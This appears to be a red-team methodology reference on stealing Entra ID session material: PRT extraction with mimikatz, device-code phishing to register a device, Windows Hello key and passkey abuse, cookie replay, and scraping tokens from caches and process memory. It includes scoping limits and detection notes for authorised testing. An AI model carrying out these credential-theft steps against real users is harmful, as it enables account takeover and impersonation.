# Cloud Azure — Endpoint Session Material: PRT, Hello Keys, Cookies, Cached Tokens

Load with code execution or a user session on an Entra-joined or registered endpoint, a stolen browser
cookie, or a device-code grant. Reading another person's tokens, registering a device and adding a key
all act as that person: test-owned accounts and devices unless the operator approves, and
`record_cleanup` every device or method registered. `roadtx`
([ROADtools](https://github.com/dirkjanm/ROADtools)) is on the pod's `PATH` (`command -v roadtx`);
`winhello_assertion/hellopoc.ps1` comes from its repository.

## Primary Refresh Token (PRT) theft

The PRT is Entra ID's equivalent of a Kerberos TGT: long-lived (90 days, renewed while in use), issued
at sign-in on a registered device, cached in LSASS by the CloudAP plugin, and paired with a session key that signs
requests. With both, you mint access tokens for almost any Entra-integrated resource with no prompt,
carrying the MFA claim of the original sign-in. Binding to a device depends on platform and protocol
version: see the macOS and Windows Hello patterns below.

```powershell
dsregcmd /status   # AzureAdPrt: YES confirms a PRT is present on this device
```

**Extraction (TPM-less devices).** With local admin/SYSTEM, pull the PRT and its DPAPI-wrapped session
key out of LSASS, derive the signing key, and mint a **PRT cookie**, a signed JWT set in a browser as
`x-ms-RefreshTokenCredential` for MFA-satisfied SSO into `login.microsoftonline.com`:

```powershell
privilege::debug
sekurlsa::cloudap                    # dumps the encrypted PRT + session-key blob
token::elevate
dpapi::cloudapkd /keyvalue:<KeyValueBlob> /unprotect   # decrypts to clear session key + derived key + context
dpapi::cloudapkd /context:<ctx> /derivedkey:<key> /prt:<PRT>   # outputs the signed PRT cookie
```

**Use without extraction (TPM-bound devices).** TPM stops the key being read, not Windows using it for
you: any code running as the logged-on user can call the token-broker APIs browsers use for silent SSO
(BrowserCore's `MicrosoftAccountTokenProvider` COM interface, WAM/MSAL) and get a fresh PRT cookie.
Tools: [ROADtoken](https://github.com/dirkjanm/ROADtoken), `RequestAADRefreshToken.exe`. With SYSTEM,
the same works through another logged-on user's process token.

## Device-code grant upgraded to a device and a PRT

**Assumption:** a password reset ends what a phished device-code sign-in gave.
**Signal:** social engineering is approved, users may register devices, and Conditional Access accepts
a registered device.
**Test:** run the device-code flow with Microsoft's **Authentication Broker** client against the Device
Registration Service; the user completes a real sign-in and MFA on Microsoft's page.

```bash
curl -s -X POST "https://login.microsoftonline.com/organizations/oauth2/v2.0/devicecode" \
  -d "client_id=29d9ed98-a469-4536-ade2-f981bc1d605e" \
  -d "scope=01cb2876-7ebd-4aa4-9cc9-d28bd4d359a9/.default offline_access openid profile"
```

With the resulting access token in `.roadtools_auth`, `roadtx device -n <name>` joins a device and
writes `<name>.pem` and `<name>.key`; `roadtx prt -r <broker-refresh-token> -c <name>.pem -k <name>.key`
gets its PRT. A Windows Hello for Business key added afterwards gives password-free persistence.
**Proof:** a new device under a test user, and a PRT that still mints tokens after the password reset;
it ends when the device object is deleted.
**Not it:** a real Windows enrolment carries hardware identifiers and a current build; public tooling
leaves no hardware IDs and a default build.
**Detection:** `AuthenticationProtocol =~ "deviceCode"` on the broker, then "Register device" minutes
later.

## A Windows Hello key used from the user's own session

**Assumption:** a Windows Hello for Business key signs only after PIN or biometric, and only
to get a PRT on its own device.
**Signal:** code execution as an ordinary user (no admin) on a device where they use Windows Hello.
**Where:** the Microsoft Passport Key Storage Provider, reachable through CNG (`NCryptOpenKey`) and
signable without a PIN prompt.
**Test:** `ROADtools/winhello_assertion/hellopoc.ps1` signs a PRT request from that session. The same
key also works as a passkey: sign the login page's FIDO challenge (the `user_handle` derives from the
tenant and user IDs) with `roadtx fidoauth`.
**Proof:** tokens with no `deviceid`, and a sign-in logged as Windows Hello for Business with empty
`DeviceDetail.deviceId`. From them follow a new device, its PRT and more passkeys.
**Not it:** a real private-window Hello sign-in can log the same: compare source IP and how often this
user does it.
**Siblings:** registering a software passkey on the user's own account (`roadtx registerpasskey`) needs a
Graph token with `UserAuthenticationMethod.ReadWrite` and the `ngcmfa` claim (`--force-ngcmfa`); enforced
attestation refuses a software key. A passkey sign-in on Windows 11 can leave its whole response in the event log for
other users of the host: `skill_ref('web-auth', 'passkeys-webauthn')` § "A passkey login response". Entra ID has
accepted such a response a second time, up to ten minutes after it issued the challenge. It has since begun to track the
counter of security keys, which does nothing for a Windows Hello passkey that always sends `0`: measure what it does now,
with a test account.

## A PRT with no device (macOS)

**Assumption:** every PRT names a registered device.
**Signal:** a Mac with Edge SSO or Platform SSO; tokens with no `deviceid`.
**Where:** macOS PRT protocol v3 issues a **deviceless PRT** (a special authorization code plus a key
generated on the spot) that Edge SSO uses; the Platform SSO v4 form adds a Secure Enclave key.
**Test:** on a test Mac, take the PRT and session key from the Keychain and request a token from
another host with `roadtx`'s PRT v3 support.
**Proof:** a token without a device claim accepted by a resource that requires no device. Try turning
such a token into a device-bound PRT; do
not assume it works.
**Not it:** Edge on that Mac using its own PRT.

## Pass-the-Cookie

Browser session cookies are DPAPI-encrypted per user and readable with local admin/SYSTEM; Chrome 127+
cookies are App-Bound and need more (`skill_ref('windows-host-methodology', 'windows-cred-stores')`).
For Entra ID the ones that matter are `ESTSAUTH`, `ESTSAUTHPERSISTENT` ("Stay Signed In") and
`ESTSAUTHLIGHT`:

```bash
mimikatz.exe privilege::debug "dpapi::chrome /in:%localappdata%\google\chrome\...\cookies /unprotect" exit
```

Set the decrypted `ESTSAUTHPERSISTENT`/`ESTSAUTH` value in a browser at `login.microsoftonline.com`:
the session is signed in, with no password and no MFA prompt.

## An admin-portal cookie as a token broker

**Assumption:** Conditional Access (compliant device, location, session lifetime) is checked
whenever a token is issued.
**Signal:** access to the browser of anyone signed in to `security.microsoft.com`, admin or not.
**Where:** the Defender portal's `sccauth` cookie. Its `/api/Auth/getToken` relays tokens On-Behalf-Of
for a fixed list: Graph, ARM, Office, Log Analytics, Purview, Threat Intelligence.
**Test:** with a test user's browser (`--remote-debugging-port=9222` reads the cookie), replay the
portal's own `getToken` request, copied from DevTools, from the pod; prove the token with one read.
**Proof:** a usable token on a machine and IP that never signed in. A one-hour session-lifetime policy
did not shorten the cookie's roughly eight hours. Session revocation or a password change ends it at
the next token request.
**Not it:** ordinary portal use also requests Graph tokens: match the token identifier in Graph
Activity Logs and set Microsoft's own egress aside.
**Siblings:** the Microsoft 365 admin portal's
`admin.cloud.microsoft/admin/api/users/getuseraccesstoken?tokenType=BusinessStoreAT&readFromCache=true`.

## Pass-the-Certificate

Between Entra-joined machines supporting NegoEx, authentication can use a short-lived **P2P
certificate** from the Entra CA. With the Pass-the-PRT material (user, tenant ID, PRT, session key,
derived key and context), [PrtToCert](https://github.com/morRubin/PrtToCert) (not in the image: operator-provisioned) requests one, valid as
long as the PRT:

```bash
RequestCert.py --tenantId <tid> --prt <PRT> --userName <user> --hexCtx <ctx> --hexDerivedKey <key>
```

[AzureADJoinedMachinePTC](https://github.com/morRubin/AzureADJoinedMachinePTC) uses it to reach a
*different* Entra-joined machine and repeat the extraction against whoever is logged on there: lateral
movement that never touches AD.

## Tokens cached on disk and in memory

- Azure CLI, in `~/.azure/`: `msal_token_cache` (access and refresh tokens) and
  `service_principal_entries` (SP secrets), `.json` in plaintext on Linux and macOS, `.bin` under
  DPAPI on Windows. `azureProfile.json`, `clouds.config` and `ErrorRecords` logs show prior logins.
- Old installs keep plaintext `accessTokens.json`, `TokenCache.dat`, `AzureRmContext.json`.
- Windows: `AppData\Local\Microsoft\IdentityCache\*` and `TokenBroker\Cache\*.tbres` (DPAPI).
- `pwsh -Command "Save-AzContext -Path /tmp/az-context.json"` dumped live Az PowerShell tokens on
  Linux/macOS with older Az.Accounts (ID tokens only on Windows); current builds leave the file's token
  cache empty and keep tokens in the MSAL cache (next section): read the file before relying on it.
- Desktop apps (Excel, Teams) hold live access tokens in **process memory**; they already passed MFA:

```bash
strings excel.dmp | grep 'eyJ0'
curl -s -H "Authorization: Bearer <token>" https://graph.microsoft.com/v1.0/me
```

## PowerShell tokens in the macOS Keychain

**Assumption:** a Mac's tokens sit in `~/.Azure` files, or behind a Keychain prompt.
**Signal:** a Mac whose user ran `Connect-AzAccount` or `Connect-MgGraph`.
**Where:** login Keychain service `Microsoft.Developer.IdentityService`, accounts `msal.cache.cae`,
`msal.cache.nocae`, `mg.msal.cache.cae`, `mg.msal.cache.nocae`. `pwsh` is already authorised for them,
so any script in that user's `pwsh` reads refresh tokens in clear from the JSON.
**Test:** on a test account, `Get-MsalCacheFromKeychain.ps1 -IncludeTokenArtifacts` (operator-provisioned),
which uses the MSAL shipped with Az.Accounts.
**Proof:** the refresh token redeems from another host, with no prompt on the Mac.
**Not it:** an item that exists but holds no token.
**Siblings:** `Disconnect-MgGraph` left the cache behind before `Microsoft.Graph.Authentication` 2.38.1.
The in-process read raised no Defender alert; spawning `security dump-keychain` did.
`Connect-MgGraph -ContextScope Process` and `Disable-AzContextAutosave -Scope Process` avoid persisting.

## Next steps

- Using the token: FOCI and client pivots → `references/entraid-enumeration-tokens.md`
- Conditional Access gaps → `references/ca-device-bypass.md`
- ADFS, Exchange Hybrid, Entra Domain Services, Arc → `references/hybrid-tokens-exchange-arc.md`
